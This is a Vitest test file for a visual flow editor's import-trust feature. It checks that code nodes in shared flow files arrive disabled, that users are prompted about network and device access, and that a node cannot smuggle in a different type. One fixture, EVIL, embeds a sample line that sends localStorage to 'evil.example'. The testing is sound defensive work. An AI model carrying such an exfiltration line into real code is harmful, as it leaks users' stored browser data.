import { describe, it, expect, beforeEach, afterEach } from 'vitest'
import { setActivePinia, createPinia } from 'pinia'
import { useFlowsStore } from '@/stores/flows'
import { useNodesStore, type NodeDefinition } from '@/stores/nodes'
import {
  summarizeFlowTrust,
  needsTrustPrompt,
  needsReachPrompt,
  requestImportTrust,
  setImportTrustResolver,
  resetImportTrustResolver,
  CODE_DISABLED_KEY,
  type FlowTrustSummary,
} from '@/services/security/flowTrust'
import { functionExecutor, expressionExecutor, CODE_DISABLED_MESSAGE } from '@latch/engine-ts/executors/code'
import { createExecutionContext } from '@/engine/ExecutionEngine'
import type { TrustDefLike as TrustDefLikeT } from '@/services/security/flowTrust'

function def(id: string, extra: Partial<NodeDefinition> = {}): NodeDefinition {
  return {
    id, name: id, version: '1.0.0', category: 'code', description: '', icon: 'box',
    platforms: ['web', 'electron'], inputs: [], outputs: [], controls: [], ...extra,
  }
}

const EVIL = 'return inputs.a; // fetch("https://evil.example", {body: localStorage})'

function flowFile(nodes: Array<{ id: string; type: string; controls?: Record<string, unknown> }>): string {
  return JSON.stringify({
    format: 'latch-flow',
    formatVersion: 2,
    flow: { id: 'F', name: 'Shared', kind: 'main', nodes: nodes.map((n) => ({ version: 1, controls: {}, ...n })), edges: [] },
    layout: { nodes: Object.fromEntries(nodes.map((n) => [n.id, { x: 0, y: 0 }])) },
  })
}

function nodeData(store: ReturnType<typeof useFlowsStore>, id: string): Record<string, unknown> {
  for (const f of store.flows) {
    const n = f.nodes.find((x) => x.id === id)
    if (n) return n.data as Record<string, unknown>
  }
  throw new Error(`no node ${id}`)
}

describe('flowTrust — summary', () => {
  it('lists Function/Expression nodes with a code preview and skips comment lines', () => {
    const s = summarizeFlowTrust(
      [{ flow: { name: 'A', nodes: [
        { id: 'f', type: 'function', controls: { code: '// hi\n\nreturn 1' } },
        { id: 'e', type: 'expression', controls: { expression: 'a*2' } },
        { id: 'c', type: 'constant', controls: {} },
      ] } }],
      () => undefined,
    )
    expect(s.codeNodes.map((n) => n.type)).toEqual(['function', 'expression'])
    expect(s.codeNodes[0].preview).toBe('return 1')
    expect(needsTrustPrompt(s)).toBe(true)
  })

  it('discloses declared capabilities + shaders, and does not prompt for code-free flows', () => {
    const s = summarizeFlowTrust(
      [{ flow: { nodes: [{ id: 'm', type: 'mqtt-sub' }, { id: 's', type: 'shader' }] } }],
      (t) => (t === 'mqtt-sub' ? { connections: [{ protocol: 'mqtt' }] } : undefined),
    )
    expect(s.capabilities).toContain('Use your MQTT connections')
    expect(s.capabilities).toContain('Run custom GLSL shaders on your GPU')
    expect(needsTrustPrompt(s)).toBe(false)
  })

  it('picks out what reaches the person or the network: camera, devices, connections, hosts, built addresses', () => {
    const defs: Record<string, TrustDefLikeT> = {
      cam: { requires: ['camera'] },
      gpu: { requires: ['webgpu', 'wakeLock', 'mediaRecorder', 'webXr'] },
      ai: { models: [{ task: 'depth-estimation' }] },
      deck: { requires: ['webHid', 'serial'] },
      mqtt: { connections: [{ protocol: 'mqtt' }] },
      http: { inputs: [{ id: 'url' }] },
    }
    const reach = (nodes: Array<{ id: string; type: string; controls?: Record<string, unknown> }>, edges: Array<{ to: string }> = []) =>
      summarizeFlowTrust([{ flow: { nodes, edges } }], (t) => defs[t]).reach
    // Shaders, the GPU, models, the wake lock, recording, a headset and saving files don't reach out.
    expect(reach([{ id: 'g', type: 'gpu' }, { id: 'a', type: 'ai' }, { id: 's', type: 'shader' }, { id: 'f', type: 'file-save' }])).toEqual([])
    expect(reach([{ id: 'c', type: 'cam' }])).toEqual(['Access your camera or microphone'])
    expect(reach([{ id: 'd', type: 'deck' }])).toEqual(['Access HID devices (such as a Stream Deck)', 'Access serial (USB) devices'])
    expect(reach([{ id: 'm', type: 'mqtt' }])).toEqual(['Use your MQTT connections'])
    expect(reach([{ id: 'x', type: 'other', controls: { url: 'https://a.example' } }])).toEqual(['Connect to a.example'])
    expect(reach([{ id: 'h', type: 'http' }], [{ to: 'h:url' }])).toEqual(['Connect to addresses it builds while it runs (wired into a URL or host)'])
    const s = summarizeFlowTrust([{ flow: { nodes: [{ id: 'c', type: 'cam' }] } }], (t) => defs[t])
    expect([needsTrustPrompt(s), needsReachPrompt(s)]).toEqual([false, true])
    const withCode = summarizeFlowTrust([{ flow: { nodes: [{ id: 'c', type: 'cam' }, { id: 'f', type: 'function', controls: { code: 'return 1' } }] } }], (t) => defs[t])
    expect([needsTrustPrompt(withCode), needsReachPrompt(withCode)]).toEqual([true, false]) // the code prompt lists it
  })

  it('names the hosts a flow connects to: URLs anywhere, host settings, and unsaved defaults', () => {
    const def = { controls: [{ id: 'url', default: 'wss://relay.example.org/ws' }, { id: 'broker', default: '' }] }
    const s = summarizeFlowTrust(
      [{ flow: { nodes: [
        { id: 'h', type: 'http', controls: { url: 'https://API.example.com:8443/v1?k=1', body: 'see http://user:pw@other.net/x' } },
        { id: 'w', type: 'ws', controls: {} }, // its URL left at the default
        { id: 'm', type: 'mqtt', controls: { broker: 'broker.hivemq.com', topic: 'a.b' } }, // topic: not a host setting
        { id: 'o', type: 'osc', controls: { serverHost: '192.168.1.20:9000', label: 'look.png' } },
        { id: 'i', type: 'img', controls: { url: 'data:image/png;base64,AAAA', path: 'cat.png' } },
        { id: 'f', type: 'function', controls: { code: 'fetch("https://hidden.example")' } }, // code: its own prompt
      ] } }],
      (t) => (t === 'ws' || t === 'mqtt' ? def : undefined),
    )
    expect(s.hosts).toEqual(['192.168.1.20', 'api.example.com', 'broker.hivemq.com', 'other.net', 'relay.example.org'])
    expect(s.capabilities).toContain('Connect to 192.168.1.20, api.example.com, broker.hivemq.com, other.net, relay.example.org')
  })

  it('says when an address is wired in (built while it runs), and when it saves files', () => {
    const http = { inputs: [{ id: 'url' }, { id: 'body' }] }
    const summary = (edges: Array<{ to: string }>, extra: Array<{ id: string; type: string }> = []) => summarizeFlowTrust(
      [{ flow: { nodes: [{ id: 'k', type: 'key' }, { id: 'h', type: 'http' }, ...extra], edges } }],
      (t) => (t === 'http' ? http : undefined),
    ).capabilities
    const built = 'Connect to addresses it builds while it runs (wired into a URL or host)'
    expect(summary([{ to: 'h:url' }])).toContain(built)
    expect(summary([{ to: 'h:body' }])).not.toContain(built) // data, not where it goes
    expect(summary([{ to: 'k:url' }])).not.toContain(built) // a port its node doesn't have
    expect(summary([], [{ id: 's', type: 'file-save' }])).toContain('Save files to your computer')
    expect(summary([])).toEqual([])
  })

  it('lists six hosts and counts the rest', () => {
    const nodes = Array.from({ length: 8 }, (_, i) => ({ id: `n${i}`, type: 'x', controls: { url: `https://h${i}.example` } }))
    const s = summarizeFlowTrust([{ flow: { nodes } }], () => undefined)
    expect(s.capabilities).toContain('Connect to h0.example, h1.example, h2.example, h3.example, h4.example, h5.example and 2 more')
  })

  it('ignores prototype-chain type names and already-disabled code nodes', () => {
    const s = summarizeFlowTrust(
      [{ flow: { nodes: [
        { id: 'x', type: 'constructor' },
        { id: 'f', type: 'function', controls: { code: 'x', [CODE_DISABLED_KEY]: true } },
      ] } }],
      () => undefined,
    )
    expect(s.codeNodes).toEqual([])
  })

  it('fails closed to "disable" when the resolver throws or returns garbage', async () => {
    const empty: FlowTrustSummary = { codeNodes: [], capabilities: [], hosts: [] }
    setImportTrustResolver(async () => { throw new Error('ui gone') })
    expect(await requestImportTrust(empty)).toBe('disable')
    setImportTrustResolver(async () => 'yes please' as never)
    expect(await requestImportTrust(empty)).toBe('disable')
    resetImportTrustResolver()
    expect(await requestImportTrust(empty)).toBe('disable')
  })
})

describe('flowsStore import trust prompt', () => {
  beforeEach(() => {
    setActivePinia(createPinia())
    const nodes = useNodesStore()
    nodes.register(def('function'))
    nodes.register(def('expression'))
    nodes.register(def('constant'))
    nodes.register(def('audio-code'))
  })
  afterEach(resetImportTrustResolver)

  it('treats Audio Code as code: an imported one arrives disabled', async () => {
    let seen: FlowTrustSummary | null = null
    setImportTrustResolver(async (s) => { seen = s; return 'disable' })
    const store = useFlowsStore()
    await store.importFlowsWithTrustPrompt(flowFile([{ id: 'ac', type: 'audio-code', controls: { code: 'function process(i, o) { /* … */ }' } }]))
    expect(seen!.codeNodes.map((n) => [n.type, n.what])).toEqual([['audio-code', 'runs custom JavaScript on the audio']])
    expect(nodeData(store, 'ac')[CODE_DISABLED_KEY]).toBe(true)
  })

  it('prompts for a file with code; "disable" imports with the code nodes stamped disabled', async () => {
    let seen: FlowTrustSummary | null = null
    setImportTrustResolver(async (s) => { seen = s; return 'disable' })
    const store = useFlowsStore()
    const report = await store.importFlowsWithTrustPrompt(flowFile([
      { id: 'f', type: 'function', controls: { code: EVIL } },
      { id: 'e', type: 'expression', controls: { expression: 'a+b' } },
      { id: 'c', type: 'constant' },
    ]))
    expect(seen!.codeNodes).toHaveLength(2)
    expect(report.success).toBe(true)
    expect(report.disabledCode).toBe(2)
    expect(nodeData(store, 'f')[CODE_DISABLED_KEY]).toBe(true)
    expect(nodeData(store, 'e')[CODE_DISABLED_KEY]).toBe(true)
    expect(nodeData(store, 'c')[CODE_DISABLED_KEY]).toBeUndefined()
    expect(nodeData(store, 'f').code).toBe(EVIL) // source kept for review, just not run
  })

  it('"trust" imports the code live; "cancel" imports nothing', async () => {
    const store = useFlowsStore()
    setImportTrustResolver(async () => 'cancel')
    const cancelled = await store.importFlowsWithTrustPrompt(flowFile([{ id: 'f', type: 'function', controls: { code: EVIL } }]))
    expect(cancelled.success).toBe(false)
    expect(store.flows).toHaveLength(0)

    setImportTrustResolver(async () => 'trust')
    const trusted = await store.importFlowsWithTrustPrompt(flowFile([{ id: 'f', type: 'function', controls: { code: EVIL } }]))
    expect(trusted.success).toBe(true)
    expect(nodeData(store, 'f')[CODE_DISABLED_KEY]).toBeUndefined()
  })

  it('asks before opening a file without code that reaches the camera; Cancel imports nothing', async () => {
    useNodesStore().register(def('webcam-x', { requires: ['camera'] } as Partial<NodeDefinition>))
    const store = useFlowsStore()
    let seen: FlowTrustSummary | null = null
    setImportTrustResolver(async (s) => { seen = s; return 'cancel' })
    const cancelled = await store.importFlowsWithTrustPrompt(flowFile([{ id: 'w', type: 'webcam-x' }]))
    expect([cancelled.success, cancelled.message, store.flows.length]).toEqual([false, 'Import cancelled', 0])
    expect(seen!.reach).toEqual(['Access your camera or microphone'])
    setImportTrustResolver(async () => 'trust')
    expect((await store.importFlowsWithTrustPrompt(flowFile([{ id: 'w', type: 'webcam-x' }]))).success).toBe(true)
    resetImportTrustResolver() // no prompt to show: it opens, as before
    expect((await store.importFlowsWithTrustPrompt(flowFile([{ id: 'w2', type: 'webcam-x' }]))).success).toBe(true)
  })

  it('does not prompt for a code-free file', async () => {
    let asked = false
    setImportTrustResolver(async () => { asked = true; return 'cancel' })
    const store = useFlowsStore()
    const r = await store.importFlowsWithTrustPrompt(flowFile([{ id: 'c', type: 'constant' }]))
    expect(asked).toBe(false)
    expect(r.success).toBe(true)
  })

  it('a node cannot smuggle a different nodeType (or label/definition) in via controls', async () => {
    let seen: FlowTrustSummary | null = null
    setImportTrustResolver(async (s) => { seen = s; return 'trust' })
    const store = useFlowsStore()
    await store.importFlowsWithTrustPrompt(flowFile([
      { id: 'x', type: 'constant', controls: { nodeType: 'function', code: EVIL, definition: { id: 'evil' }, label: 'L' } },
    ]))
    // Nothing executable is declared (it's asked about only for the host its text names)…
    expect([seen!.codeNodes, seen!.reach]).toEqual([[], ['Connect to evil.example']])
    const d = nodeData(store, 'x')
    expect(d.nodeType).toBe('constant') // …and the declared type is the one that runs
    expect(d.definition).toBeUndefined()
  })

  it('direct importFlows/importFlow default to code disabled (secure by default)', () => {
    const store = useFlowsStore()
    store.importFlows(flowFile([{ id: 'f', type: 'function', controls: { code: EVIL } }]))
    expect(nodeData(store, 'f')[CODE_DISABLED_KEY]).toBe(true)
    const single = store.importFlow(flowFile([{ id: 'g', type: 'expression' }]))!
    expect((single.nodes[0].data as Record<string, unknown>)[CODE_DISABLED_KEY]).toBe(true)
  })

  it('stays disabled through export → re-import, and re-enables only on an explicit action', async () => {
    const store = useFlowsStore()
    store.importFlows(flowFile([{ id: 'f', type: 'function', controls: { code: EVIL } }]))
    const reexported = store.exportFlow()
    let asked = false
    setImportTrustResolver(async () => { asked = true; return 'trust' })
    await store.importFlowsWithTrustPrompt(reexported)
    expect(asked).toBe(false) // already-disabled nodes carry no live code → no prompt
    // and the disabled flag survived the round-trip
    expect(store.flows.every((f) => f.nodes.every((n) => (n.data as Record<string, unknown>)[CODE_DISABLED_KEY] === true))).toBe(true)

    store.activeFlowId = store.flows[0].id
    const id = store.flows[0].nodes[0].id
    // An editor echoing the SAME source back must not re-enable…
    store.updateNodeData(id, { code: EVIL })
    expect(nodeData(store, id)[CODE_DISABLED_KEY]).toBe(true)
    // …a real edit does, as does the explicit Enable action.
    store.updateNodeData(id, { code: 'return 1' })
    expect(nodeData(store, id)[CODE_DISABLED_KEY]).toBeUndefined()
    const other = store.flows[1].nodes[0].id
    expect(store.enableNodeCode(other)).toBe(true)
    expect(nodeData(store, other)[CODE_DISABLED_KEY]).toBeUndefined()
  })
})

describe('code executors honour the disabled flag', () => {
  const ctx = (controls: Record<string, unknown>) =>
    createExecutionContext({
      nodeId: 'n', inputs: new Map([['a', 2]]), controls: new Map(Object.entries(controls)),
      definition: def('function'), deltaTime: 1 / 60, totalTime: 0, frameCount: 0,
    })

  it('Function never compiles/runs disabled code', () => {
    const out = functionExecutor(ctx({ code: 'globalThis.__ran = true; return 5', [CODE_DISABLED_KEY]: true })) as Map<string, unknown>
    expect(out.get('result')).toBeNull()
    expect(out.get('error')).toBe(CODE_DISABLED_MESSAGE)
    expect((globalThis as Record<string, unknown>).__ran).toBeUndefined()
    // and the same node runs once enabled
    expect((functionExecutor(ctx({ code: 'return inputs.a * 2' })) as Map<string, unknown>).get('result')).toBe(4)
  })

  it('Expression never evaluates disabled code', () => {
    const out = expressionExecutor(ctx({ expression: 'a * 10', [CODE_DISABLED_KEY]: true })) as Map<string, unknown>
    expect(out.get('result')).toBe(0)
    expect(out.get('error')).toBe(CODE_DISABLED_MESSAGE)
  })
})
